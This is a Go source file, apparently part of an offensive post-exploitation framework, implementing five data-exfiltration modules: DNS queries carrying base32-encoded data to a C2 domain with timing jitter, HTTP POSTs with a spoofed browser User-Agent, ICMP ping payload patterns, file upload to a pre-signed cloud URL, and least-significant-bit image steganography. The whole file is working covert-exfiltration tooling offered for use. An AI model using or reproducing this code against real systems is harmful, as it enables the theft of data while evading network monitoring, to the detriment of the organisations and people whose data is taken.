package exfil

import (
	"bytes"
	"encoding/base32"
	"encoding/hex"
	"fmt"
	"image"
	"image/color"
	"image/png"
	"io"
	"math/rand"
	"net"
	"net/http"
	"os"
	"os/exec"
	"runtime"
	"strings"
	"time"

	"holoflux/core"
)

func init() {
	core.Register(&DNSExfil{})
	core.Register(&HTTPExfil{})
	core.Register(&ICMPExfil{})
	core.Register(&CloudExfil{})
	core.Register(&Steganography{})
}

// ── DNSExfil ────────────────────────────────────────────────────────────────

type DNSExfil struct{ ctx *core.AgentContext }

func (p *DNSExfil) Name() string             { return "dns_exfil" }
func (p *DNSExfil) Category() string          { return "exfil" }
func (p *DNSExfil) Tags() []string            { return []string{"exfil", "dns", "covert"} }
func (p *DNSExfil) Platform() []string        { return []string{"*"} }
func (p *DNSExfil) RequiresPrivilege() string { return "none" }
func (p *DNSExfil) RiskLevel() int            { return 3 }
func (p *DNSExfil) Dependencies() []string    { return nil }
func (p *DNSExfil) Options() []core.Option {
	return []core.Option{
		{Name: "DOMAIN", Type: "string", Required: true, Description: "C2 domain to query"},
		{Name: "DATA", Type: "string", Required: true, Description: "data to exfiltrate"},
		{Name: "CHUNK_SIZE", Type: "int", Default: 30, Description: "bytes per DNS label"},
	}
}
func (p *DNSExfil) Init(ctx *core.AgentContext) error { p.ctx = ctx; return nil }
func (p *DNSExfil) Cleanup() error                    { return nil }

func (p *DNSExfil) Execute(args map[string]string) (core.Result, error) {
	domain := args["DOMAIN"]
	data := args["DATA"]
	chunkSize := 30

	encoded := base32.StdEncoding.WithPadding(base32.NoPadding).EncodeToString([]byte(data))
	encoded = strings.ToLower(encoded)

	var sent int
	for i := 0; i < len(encoded); i += chunkSize {
		end := i + chunkSize
		if end > len(encoded) {
			end = len(encoded)
		}
		label := encoded[i:end]
		query := fmt.Sprintf("%s.%s", label, domain)
		net.LookupTXT(query)
		sent++
		// jitter between queries
		time.Sleep(time.Duration(50+rand.Intn(200)) * time.Millisecond)
	}

	return core.Result{
		Success: true,
		Output:  fmt.Sprintf("sent %d DNS queries to *.%s (%d bytes encoded)", sent, domain, len(data)),
	}, nil
}

// ── HTTPExfil ───────────────────────────────────────────────────────────────

type HTTPExfil struct{ ctx *core.AgentContext }

func (p *HTTPExfil) Name() string             { return "http_exfil" }
func (p *HTTPExfil) Category() string          { return "exfil" }
func (p *HTTPExfil) Tags() []string            { return []string{"exfil", "http"} }
func (p *HTTPExfil) Platform() []string        { return []string{"*"} }
func (p *HTTPExfil) RequiresPrivilege() string { return "none" }
func (p *HTTPExfil) RiskLevel() int            { return 2 }
func (p *HTTPExfil) Dependencies() []string    { return nil }
func (p *HTTPExfil) Options() []core.Option {
	return []core.Option{
		{Name: "URL", Type: "string", Required: true, Description: "target URL"},
		{Name: "DATA", Type: "string", Required: true, Description: "data to send"},
		{Name: "CONTENT_TYPE", Type: "string", Default: "application/json", Description: "Content-Type header"},
	}
}
func (p *HTTPExfil) Init(ctx *core.AgentContext) error { p.ctx = ctx; return nil }
func (p *HTTPExfil) Cleanup() error                    { return nil }

func (p *HTTPExfil) Execute(args map[string]string) (core.Result, error) {
	url := args["URL"]
	data := args["DATA"]
	ct := "application/json"
	if v, ok := args["CONTENT_TYPE"]; ok && v != "" {
		ct = v
	}

	req, err := http.NewRequest("POST", url, bytes.NewBufferString(data))
	if err != nil {
		return core.Result{Error: err.Error()}, nil
	}
	req.Header.Set("Content-Type", ct)
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")

	client := &http.Client{Timeout: 30 * time.Second}
	resp, err := client.Do(req)
	if err != nil {
		return core.Result{Error: err.Error()}, nil
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)

	return core.Result{
		Success: resp.StatusCode >= 200 && resp.StatusCode < 300,
		Output:  fmt.Sprintf("POST %s → %d (%d bytes sent, %d bytes response)", url, resp.StatusCode, len(data), len(body)),
	}, nil
}

// ── ICMPExfil ───────────────────────────────────────────────────────────────

type ICMPExfil struct{ ctx *core.AgentContext }

func (p *ICMPExfil) Name() string             { return "icmp_exfil" }
func (p *ICMPExfil) Category() string          { return "exfil" }
func (p *ICMPExfil) Tags() []string            { return []string{"exfil", "icmp", "covert"} }
func (p *ICMPExfil) Platform() []string        { return []string{"*"} }
func (p *ICMPExfil) RequiresPrivilege() string { return "none" }
func (p *ICMPExfil) RiskLevel() int            { return 3 }
func (p *ICMPExfil) Dependencies() []string    { return nil }
func (p *ICMPExfil) Options() []core.Option {
	return []core.Option{
		{Name: "HOST", Type: "address", Required: true, Description: "target host"},
		{Name: "DATA", Type: "string", Required: true, Description: "data to exfiltrate"},
	}
}
func (p *ICMPExfil) Init(ctx *core.AgentContext) error { p.ctx = ctx; return nil }
func (p *ICMPExfil) Cleanup() error                    { return nil }

func (p *ICMPExfil) Execute(args map[string]string) (core.Result, error) {
	host := args["HOST"]
	data := args["DATA"]

	// Encode data as hex, split into 32-byte chunks, send as ping padding
	encoded := hex.EncodeToString([]byte(data))
	chunkSize := 64 // 32 bytes = 64 hex chars
	var sent int

	for i := 0; i < len(encoded); i += chunkSize {
		end := i + chunkSize
		if end > len(encoded) {
			end = len(encoded)
		}
		chunk := encoded[i:end]

		switch runtime.GOOS {
		case "windows":
			// ping -n 1 -l SIZE HOST — padding is not directly controllable,
			// but we use the size as a covert channel signal
			exec.Command("ping", "-n", "1", "-l", fmt.Sprintf("%d", len(chunk)), host).Run()
		default:
			// linux: ping -c 1 -p PATTERN HOST
			exec.Command("ping", "-c", "1", "-p", chunk[:minInt(16, len(chunk))], host).Run()
		}
		sent++
		time.Sleep(time.Duration(100+rand.Intn(300)) * time.Millisecond)
	}

	return core.Result{
		Success: true,
		Output:  fmt.Sprintf("sent %d ICMP packets to %s (%d bytes encoded)", sent, host, len(data)),
	}, nil
}

// ── CloudExfil ──────────────────────────────────────────────────────────────

type CloudExfil struct{ ctx *core.AgentContext }

func (p *CloudExfil) Name() string             { return "cloud_exfil" }
func (p *CloudExfil) Category() string          { return "exfil" }
func (p *CloudExfil) Tags() []string            { return []string{"exfil", "cloud"} }
func (p *CloudExfil) Platform() []string        { return []string{"*"} }
func (p *CloudExfil) RequiresPrivilege() string { return "none" }
func (p *CloudExfil) RiskLevel() int            { return 3 }
func (p *CloudExfil) Dependencies() []string    { return nil }
func (p *CloudExfil) Options() []core.Option {
	return []core.Option{
		{Name: "UPLOAD_URL", Type: "string", Required: true, Description: "pre-signed PUT URL"},
		{Name: "FILE", Type: "path", Required: true, Description: "file to upload"},
	}
}
func (p *CloudExfil) Init(ctx *core.AgentContext) error { p.ctx = ctx; return nil }
func (p *CloudExfil) Cleanup() error                    { return nil }

func (p *CloudExfil) Execute(args map[string]string) (core.Result, error) {
	uploadURL := args["UPLOAD_URL"]
	filePath := args["FILE"]

	f, err := os.Open(filePath)
	if err != nil {
		return core.Result{Error: fmt.Sprintf("open %s: %v", filePath, err)}, nil
	}
	defer f.Close()

	stat, _ := f.Stat()
	req, err := http.NewRequest("PUT", uploadURL, f)
	if err != nil {
		return core.Result{Error: err.Error()}, nil
	}
	req.ContentLength = stat.Size()
	req.Header.Set("Content-Type", "application/octet-stream")

	client := &http.Client{Timeout: 5 * time.Minute}
	resp, err := client.Do(req)
	if err != nil {
		return core.Result{Error: err.Error()}, nil
	}
	defer resp.Body.Close()

	return core.Result{
		Success: resp.StatusCode >= 200 && resp.StatusCode < 300,
		Output:  fmt.Sprintf("PUT %s → %d (%d bytes uploaded)", uploadURL, resp.StatusCode, stat.Size()),
	}, nil
}

// ── Steganography ───────────────────────────────────────────────────────────

type Steganography struct{ ctx *core.AgentContext }

func (p *Steganography) Name() string             { return "steganography" }
func (p *Steganography) Category() string          { return "exfil" }
func (p *Steganography) Tags() []string            { return []string{"exfil", "steganography", "covert"} }
func (p *Steganography) Platform() []string        { return []string{"*"} }
func (p *Steganography) RequiresPrivilege() string { return "none" }
func (p *Steganography) RiskLevel() int            { return 2 }
func (p *Steganography) Dependencies() []string    { return nil }
func (p *Steganography) Options() []core.Option {
	return []core.Option{
		{Name: "IMAGE", Type: "path", Required: true, Description: "cover image (PNG)"},
		{Name: "DATA", Type: "string", Required: true, Description: "data to embed"},
		{Name: "OUTPUT", Type: "path", Required: true, Description: "output image path"},
	}
}
func (p *Steganography) Init(ctx *core.AgentContext) error { p.ctx = ctx; return nil }
func (p *Steganography) Cleanup() error                    { return nil }

func (p *Steganography) Execute(args map[string]string) (core.Result, error) {
	imgPath := args["IMAGE"]
	data := args["DATA"]
	outPath := args["OUTPUT"]

	f, err := os.Open(imgPath)
	if err != nil {
		return core.Result{Error: fmt.Sprintf("open image: %v", err)}, nil
	}
	defer f.Close()

	img, _, err := image.Decode(f)
	if err != nil {
		return core.Result{Error: fmt.Sprintf("decode image: %v", err)}, nil
	}

	bounds := img.Bounds()
	capacity := (bounds.Dx() * bounds.Dy() * 3) / 8 // 3 channels, 1 bit each
	dataBytes := []byte(data)

	if len(dataBytes)+4 > capacity {
		return core.Result{Error: fmt.Sprintf("data too large: %d bytes, capacity %d bytes", len(dataBytes), capacity)}, nil
	}

	// Prepend 4-byte length header
	payload := make([]byte, 4+len(dataBytes))
	payload[0] = byte(len(dataBytes) >> 24)
	payload[1] = byte(len(dataBytes) >> 16)
	payload[2] = byte(len(dataBytes) >> 8)
	payload[3] = byte(len(dataBytes))
	copy(payload[4:], dataBytes)

	// LSB encode into new image
	out := image.NewRGBA(bounds)
	bitIdx := 0
	totalBits := len(payload) * 8

	for y := bounds.Min.Y; y < bounds.Max.Y; y++ {
		for x := bounds.Min.X; x < bounds.Max.X; x++ {
			r, g, b, a := img.At(x, y).RGBA()
			nr, ng, nb := uint8(r>>8), uint8(g>>8), uint8(b>>8)

			if bitIdx < totalBits {
				nr = setBit(nr, getBit(payload, bitIdx))
				bitIdx++
			}
			if bitIdx < totalBits {
				ng = setBit(ng, getBit(payload, bitIdx))
				bitIdx++
			}
			if bitIdx < totalBits {
				nb = setBit(nb, getBit(payload, bitIdx))
				bitIdx++
			}

			out.Set(x, y, color.RGBA{R: nr, G: ng, B: nb, A: uint8(a >> 8)})
		}
	}

	outFile, err := os.Create(outPath)
	if err != nil {
		return core.Result{Error: err.Error()}, nil
	}
	defer outFile.Close()

	if err := png.Encode(outFile, out); err != nil {
		return core.Result{Error: err.Error()}, nil
	}

	return core.Result{
		Success: true,
		Output:  fmt.Sprintf("embedded %d bytes into %s → %s (%dx%d, capacity %d bytes)", len(dataBytes), imgPath, outPath, bounds.Dx(), bounds.Dy(), capacity),
	}, nil
}

func getBit(data []byte, idx int) byte {
	return (data[idx/8] >> (7 - uint(idx%8))) & 1
}

func setBit(val byte, bit byte) byte {
	return (val & 0xFE) | bit
}

func minInt(a, b int) int {
	if a < b {
		return a
	}
	return b
}
